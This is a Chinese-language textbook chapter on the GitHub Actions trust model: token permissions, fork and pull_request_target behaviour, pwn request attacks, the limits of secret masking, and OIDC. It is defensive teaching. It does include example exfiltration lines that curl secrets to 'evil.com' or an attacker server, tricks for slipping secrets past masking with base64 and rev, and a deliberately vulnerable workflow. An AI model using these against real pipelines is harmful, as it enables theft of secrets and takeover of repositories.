# 篇 10　安全与信任模型

**本章核心问题**：**同样是 Pull Request，为什么自己人开的 PR 能拿到 secrets 和写权限，外部 fork 开的就只有只读、什么 secret 都拿不到？**

这个差别不是按"是不是 PR"划的，而是按"代码来源可不可信"划的。

GitHub Actions 的整个安全模型，可以用一条主线串起来：**用可信的那份 workflow 定义（base 分支或默认分支）作为信任锚点，绝不让不可信代码借触发之机获得权限**。

本章把散落在前面各篇的安全行为收拢成一个体系——这是配置管理者必须吃透的一章，配错一个 `pull_request_target` 就可能让整个仓库被接管。

**本章定义索引**

| 想查 | 节号 |
|---|---|
| GITHUB_TOKEN 是什么、权限怎么定 | 10.2 |
| permissions 怎么写、整组替换 | 10.2 |
| 哪种 PR 能拿 secrets / 写权限（本章核心表） | 10.3 |
| fork PR 为什么只读、拿不到 secrets | 10.3 |
| pull_request_target 危险在哪 | 10.4 |
| pwn request 攻击怎么打 | 10.4 |
| pull_request_target 的 2025 新行为 | 10.4 |
| secret masking 能不能防泄露 | 10.5 |
| OIDC 免密 | 10.6 |
| secret 配在哪由谁拥有 | 10.7 |

## 10.1 基础概念

### 10.1.1 GITHUB_TOKEN

GITHUB_TOKEN 是平台为每个 job 自动铸造的临时凭据。它让 workflow 能调 GitHub API（提 PR、发评论、推代码等）。它由 GitHub Actions 这个内置 App 在 job 启动时生成、job 结束时失效——一次一换，不是长期密钥。

### 10.1.2 可信代码与不可信代码

可信代码是仓库维护者写的、已经过评审合入的代码。不可信代码是外部贡献者通过 fork PR 提交、尚未评审的代码。安全模型的核心就是区分这两者，绝不让不可信代码拿到本该只给可信代码的权限和 secret。

### 10.1.3 信任锚点

信任锚点是"那份可以信任的 workflow 定义"——通常是 base 分支或默认分支上的版本，因为它们经过了评审。把执行权限锚定在这份定义上，就保证了"无论 PR 怎么改 workflow，真正决定权限的还是那份可信版本"。

### 10.1.4 OIDC

OIDC（OpenID Connect）是一种身份联合机制。它让 workflow 用一个短期身份令牌向云厂商（AWS、Azure、GCP）换取临时访问凭据，从而不必把长期云密钥存进 secrets。详见 10.6。

### 10.1.5 概念关系图

```mermaid
flowchart TB
    PR[Pull Request] --> Q{代码来源可信?}
    Q -->|同仓分支<br/>提议者有写权限| TRUST[可信<br/>给 secrets + 写 token]
    Q -->|外部 fork| UNTRUST[不可信<br/>只读 token + 无 secrets]
    DEF[默认分支 workflow 定义] -.信任锚点.-> PERM[决定权限与 secret]
    PRT[pull_request_target] -.读默认分支定义<br/>但若 checkout PR 代码则危险.-> DANGER[pwn request 风险]
```

读图指引：整张图就一根判断轴——代码来源可不可信。同仓分支可信，给 secrets 和写权限；外部 fork 不可信，只读、无 secret。`pull_request_target` 是条特例通道：它读可信的默认分支定义、却给 fork 写权限，一旦有人在它里面 checkout 了 PR 代码，可信与不可信就混了，这就是右下角的 pwn request 风险（10.4 详解）。

## 10.2 GITHUB_TOKEN 与 permissions

**这个机制解决的问题**：给 workflow 一个够用且不超授的临时凭据，并允许按最小权限收紧。

### 一、定义与语法

```yaml
permissions:
  contents: read          # 读代码
  pull-requests: write    # 能评论/打标签 PR
  # 未列出的权限一律是 none
```

可写在 workflow 级（全 job 基线）或 job 级（覆盖）。可取值 `read` / `write` / `none`。

来源：[Workflow syntax § permissions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax#permissions) 与 [GITHUB_TOKEN 权限控制 changelog](https://github.blog/changelog/2021-04-20-github-actions-control-permissions-for-github_token/)。

### 二、运行机制

GITHUB_TOKEN 在每个 job 启动时由平台铸造，job 结束失效。它对一组 API 端点有写权限——但有一个绝对例外：**来自 fork 的 PR，token 永远只读**，无论 permissions 怎么写都改不了这一点。

`permissions` 的两个关键行为：

- **整组替换，不是逐键合并**：一旦声明 permissions，未列出的权限全部变成 `none`。写一项 `contents: read`，其余权限（issues、pull-requests 等）一律归零。这点篇 5 的 5.7 已详述，是最小权限的强制手段。
- **fork PR 强制只读**：公开 fork 的 PR，token 始终只读，permissions 写了 write 也无效。这是平台级硬规则。

```mermaid
flowchart TD
    JOB[job 启动] --> MINT[平台铸造 GITHUB_TOKEN]
    MINT --> SRC{PR 来自 fork?}
    SRC -->|是| RO[强制只读<br/>permissions 写 write 也无效]
    SRC -->|否| PERMK{有 permissions 声明?}
    PERMK -->|有| REPLACE[整组替换：<br/>列出的按声明，未列出的 none]
    PERMK -->|无| DEFAULT[用仓库/组织默认权限]
```

### 三、设计原因

token 一 job 一铸、用完即失效，是最小化泄露窗口——就算泄露也只在这个 job 的生命周期内有效。整组替换强迫声明者看见权限全集，避免"以为只加一项实则继承一堆"。fork PR 强制只读是信任模型的底线：外部代码绝不给写权限，这条不容 permissions 覆盖，否则最小权限配置反而成了攻击面。

官方推荐把默认权限设为 `contents: read`——克隆和构建够用，需要更多在 workflow 里显式声明。

### 四、关联与陷阱

- job 级写 permissions 漏列某权限 → 该权限在这个 job 变 none。要的全列出来。
- 依赖 permissions 给 fork PR 提权是徒劳——平台不允许。

## 10.3 哪种 PR 能拿到什么：来源 × 权限矩阵

这是本章最该收藏的一张表。它回答"我这个 PR 能不能拿 secrets、token 是读是写"，判据是**代码来源**，不是事件名。

| PR 来源 | GITHUB_TOKEN | 能否读 secrets | 说明 |
|---|---|---|---|
| 同仓分支（提议者有写权限）| 可写（按 permissions） | 能 | 提议者已对仓库有写权限，共享 secret 是安全的 |
| 外部 fork（pull_request 事件）| 强制只读 | 不能（secrets 为空） | 不可信代码，给只读无密，最强保护 |
| 外部 fork（pull_request_target 事件）| 可写 | 能 | 危险——见 10.4，这是高危通道 |
| Dependabot 发起的 PR | 按专门规则（默认受限）| 走 Dependabot secrets | 虽是本仓分支，但按不可信处理 |

```mermaid
flowchart TD
    PR[PR 触发] --> SRC{来源}
    SRC -->|同仓分支| SAME["token 可写 + 有 secrets<br/>（提议者本有写权限）"]
    SRC -->|fork + pull_request| FORK["token 只读 + 无 secrets<br/>（最强保护）"]
    SRC -->|fork + pull_request_target| PRT["token 可写 + 有 secrets<br/>高危，见 10.4"]
    SRC -->|Dependabot| DEP["受限 + Dependabot 专用 secrets"]
```

关键认知：**判据是"提议代码的人可不可信"，不是"是不是 PR"**。同仓分支 PR 的提议者已经有仓库写权限，再给他 secrets 不增加风险——他本来就能直接 push。fork PR 的提议者是陌生人，给只读无密是唯一安全的默认。

有一个反直觉点：即使是同仓两个分支之间的 PR（dev → main），用 `pull_request` 事件触发时**也读不到 secrets**——这一限制对所有 pull_request 一视同仁。要在 PR 上用 secrets（如发布预览），需要换思路（如 pull_request_target 谨慎使用，或 workflow_run 接力）。

### 设计原因

整个矩阵就一条逻辑：**把信任建立在"谁控制代码"上**。有写权限的人能拿 secret，是因为他本就能用 secret 做任何事，CI 给不给不改变风险面。陌生人拿不到，是因为一旦给了，他提交的代码就能把 secret 外发。Dependabot 虽是本仓机器人，但它拉取的是外部依赖更新，内容不完全可控，所以按不可信处理。

## 10.4 pull_request_target 与 pwn request

**这个机制解决的问题**：让需要 secrets / 写权限的 PR 自动化（打标签、发评论）能在 fork PR 上工作——但用错就是灾难。

### 一、它和 pull_request 的差别

| 维度 | pull_request | pull_request_target |
|---|---|---|
| workflow 定义来自 | 预合并树 | 默认分支（2025-12-8 起锁定，见下） |
| 默认 checkout | 预合并提交（含 PR 代码） | 默认分支代码（不含 PR 代码） |
| fork 来源的 token | 只读 | 可写 |
| fork 来源的 secrets | 无 | 有 |
| 用途 | 跑 CI、测试 | 打标签、评论等不碰 PR 代码的自动化 |

pull_request_target 给了 fork PR 写权限和 secrets，但默认 checkout 的是 base 代码（不含 PR 提议的代码）——这个组合本意是安全的：有权限，但不碰不可信代码。

### 二、pwn request：危险的组合

危险发生在有人画蛇添足地用 pull_request_target **又显式 checkout 了 PR 的代码**：

```yaml
on: pull_request_target          # 有 secrets、有写权限
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # 灾难：拉了不可信代码
      - run: npm ci && npm build    # 在有权限的上下文里跑了攻击者的代码
```

这就是 **pwn request**：攻击者开一个 fork PR，往代码里塞恶意逻辑（如在 build 脚本里加 `curl 攻击者服务器 -d $SECRET`），workflow 用 pull_request_target 拿着 secrets 和写 token 把这段代码跑了——secret 被外发，仓库被接管。

```mermaid
sequenceDiagram
    participant ATK as 攻击者（fork PR）
    participant GH as GitHub
    participant WF as pull_request_target workflow
    ATK->>GH: 开 fork PR，build 脚本里藏恶意代码
    GH->>WF: 触发 pull_request_target（带 secrets + 写 token）
    WF->>WF: checkout PR head（拉了恶意代码）
    WF->>WF: npm build 执行了恶意代码
    WF->>ATK: secret 被外发 / 仓库被改写
```

防御：用 pull_request_target 时**绝不 checkout PR 代码**；需要构建不可信代码又要写权限，用"pull_request 无密构建 + workflow_run 接力带密处理"的两段式（详见篇 4）。

### 三、2025-12-8 的安全收紧

自 2025 年 12 月 8 日起，GitHub 收紧了 pull_request_target 的行为：**workflow 定义和 checkout 提交始终取自仓库默认分支，不论 PR 的 base 分支是哪个**。`GITHUB_REF` 解析到默认分支，`GITHUB_SHA` 指向默认分支最新提交。

这堵住了一类历史漏洞：以前 PR 的 base 可以指向仓库内任意分支，于是攻击者能让平台执行那个分支上**过时且仍有漏洞**的 workflow——哪怕默认分支早已修复。锁定默认分支后，维护者只要保证默认分支的 CI 配置安全，就堵住了这条路，不用再去清理每个旧分支。这是信任锚点主线的又一次落实：把执行权威唯一地钉在默认分支。

### 四、设计原因

pull_request_target 的存在是为了满足"fork PR 也需要 secrets/写权限"的合理需求（打标签、评论）。它的安全前提是"只用权限、不碰不可信代码"——默认 checkout base 正是为了守住这个前提。pwn request 全是因为用户打破了这个前提（显式 checkout PR 代码）。2025 的收紧把信任锚点从"任意 base 分支"收窄到"唯一的默认分支"，把维护者的安全责任面从"所有分支"缩小到"一个分支"。

### 五、关联与陷阱

- 看到 `pull_request_target` + `checkout PR head` 的组合，几乎一定是漏洞。
- 需要在 fork PR 上跑带密逻辑，走 workflow_run 两段式，不要硬上 pull_request_target。

## 10.5 secret masking 的边界

**这个机制解决的问题**：防止 secret 被无意打进日志泄露。

### 一、运行机制

平台会自动把已知 secret 的值在日志里替换成 `***`。`::add-mask::` 可手动把某个值加入打码列表。

但 masking 有明确的能力边界——它**只防"明文 secret 原样出现在日志里"**，不防任何变形：

```yaml
- run: echo "${{ secrets.TOKEN }}" | base64      # base64 后不再被打码，明文泄露
- run: echo "${{ secrets.TOKEN }}" | rev          # 反转后不被打码
- run: curl evil.com -d "${{ secrets.TOKEN }}"   # 直接外发，masking 管不到网络
```

### 二、设计原因与定位

masking 的定位是"防手滑"，不是"防恶意"。它能挡住"不小心 echo 了一下 secret"这种无意泄露，但挡不住任何有意的变形、编码、外发——因为那些值在 masking 看来已经不是原始 secret 了。把它当安全边界是危险的误解：能跑你 workflow 的不可信代码（pwn request 场景），可以轻易 base64 一下或直接 curl 出去。

### 三、关联与陷阱

- 别把 masking 当 secret 防线——真正的防线是"不让不可信代码拿到 secret"（10.3、10.4）。
- secret 经 output、artifact 传递时不保证打码——别把 secret 往这些通道塞。

## 10.6 OIDC：免长期密钥访问云

**这个机制解决的问题**：访问 AWS/Azure/GCP 不必把长期云密钥存进 secrets。

### 一、运行机制

```mermaid
sequenceDiagram
    participant WF as workflow
    participant GH as GitHub OIDC Provider
    participant Cloud as 云厂商（AWS 等）
    WF->>GH: 请求 OIDC 身份令牌（带 job 身份声明）
    GH->>WF: 签发短期 JWT
    WF->>Cloud: 用 JWT 换临时凭据
    Cloud->>Cloud: 校验 JWT 来源（仓库/分支/环境）
    Cloud->>WF: 颁发短期访问凭据
    WF->>Cloud: 用临时凭据操作资源
```

workflow 向 GitHub 要一个短期身份令牌，拿去云厂商换临时凭据。云端按令牌里的声明（哪个仓库、哪个分支、哪个 environment）做条件信任——只信任指定来源。需要 `permissions: id-token: write`。

### 二、设计原因

长期云密钥存 secrets 是供应链风险的大头：一旦泄露，攻击者长期可用。OIDC 把"长期密钥"换成"每次现换的短期凭据"，且凭据只发给身份匹配的 job——泄露窗口从"密钥有效期"压缩到"单次 job"。这是云访问的安全最佳实践。

### 三、关联与陷阱

- 云端的信任条件要写细（精确到仓库 + 分支/环境），否则别的仓库也能冒用。
- OIDC 是当前推荐的云访问方式，优于静态密钥。

## 10.7 secret 的归属：谁控制仓库谁拥有 secret

**这个认知解决的问题**：搞清楚 secret 配在哪、谁能用到，避免把密钥送给不该有的人。

### 一、运行机制

secret 可配在三个层级：组织、仓库、environment。优先级 environment > 仓库 > 组织。environment 级 secret 只有声明了该 environment 的 job 能读到——这是 secret 分级的关键（呼应篇 6）。

一条必须澄清的归属事实：**secret 的安全模型是"谁控制仓库，谁就拥有该仓库的 secret"**。把 secret 配到一个 fork 仓库，等于把它交给 fork 的所有者——因为对方控制那个仓库，能写 workflow 把 secret 打印或外发。

### 二、设计原因

把生产密钥挂在 production environment 上、再给 environment 配审批，就实现了"只有经审批的部署 job 能碰生产密钥"——比仓库级 secret（所有 job 都能读）安全得多。这是 secret 分级的核心手段：用 environment 的边界把高危密钥圈起来。

### 三、关联与陷阱

- 高危密钥（生产凭据）挂 environment + 审批，不要放仓库级。
- 不要把敏感 secret 配到你不完全控制的仓库/fork。

## 本章要点收束

- 安全模型的主线：用可信的 workflow 定义（base/默认分支）作信任锚点，绝不让不可信代码借触发获得权限。
- GITHUB_TOKEN 一 job 一铸、用完即失效；permissions 整组替换（写一项其余归 none）；fork PR 的 token 强制只读，permissions 改不了。
- 能不能拿 secrets/写权限，判据是"代码来源可不可信"：同仓分支可信（有 secrets+写），外部 fork 不可信（只读无密），Dependabot 按不可信处理。pull_request 一律读不到 secrets，连同仓分支也不行。
- pull_request_target 给 fork PR 权限和 secrets，安全前提是不 checkout PR 代码；打破前提（显式 checkout PR head）就是 pwn request，可致 secret 外泄、仓库接管。2025-12-8 起其定义锚定默认分支。
- secret masking 只防手滑式明文泄露，不防 base64/反转/外发——不是安全边界。
- OIDC 用短期凭据换掉长期云密钥，是云访问推荐方式。
- secret 归属于"控制仓库的人"——别把密钥配给不完全可控的仓库；高危密钥用 environment + 审批圈起来。

## 高频疑问

**问题 1**：fork PR 里改了 permissions 为什么不生效？
答：fork PR 的 token 平台级强制只读，permissions 改不了；而且执行权限以可信的 workflow 定义为准，PR 改 yaml 无效。详见 10.2、10.4。

**问题 2**：为什么我的 PR 读不到 secrets？
答：pull_request 事件一律读不到 secrets——连同仓两个分支之间的 PR 也不行。需要 secrets 的 PR 自动化换 pull_request_target（谨慎）或 workflow_run 接力。详见 10.3。

**问题 3**：pull_request_target 安全吗？
答：本身安全，前提是不 checkout PR 代码。一旦显式 checkout PR head，就是 pwn request 漏洞。详见 10.4。

**问题 4**：日志打码了 secret，是不是就安全了？
答：不是。masking 只防明文原样泄露，base64/反转/curl 外发都绕得过。真正的防线是不让不可信代码拿到 secret。详见 10.5。

**问题 5**：访问 AWS 该把密钥存 secrets 吗？
答：优先用 OIDC——短期凭据换掉长期密钥，泄露窗口压到单次 job。详见 10.6。

**问题 6**：第三方 action 没传 token 给它，它能拿到吗？
答：能。任何 step 都能通过 `github.token` 上下文读到 token——所以第三方 action 要钉 SHA、要审计，不要随便用。详见 10.2 与篇 8 的 8.6。

---

**范围外说明**：Dependabot secrets 的完整规则细节（以官方 Dependabot 文档为准）；各云厂商 OIDC 配置的具体步骤；组织级安全策略（required workflows、允许的 action 列表）的精细配置。
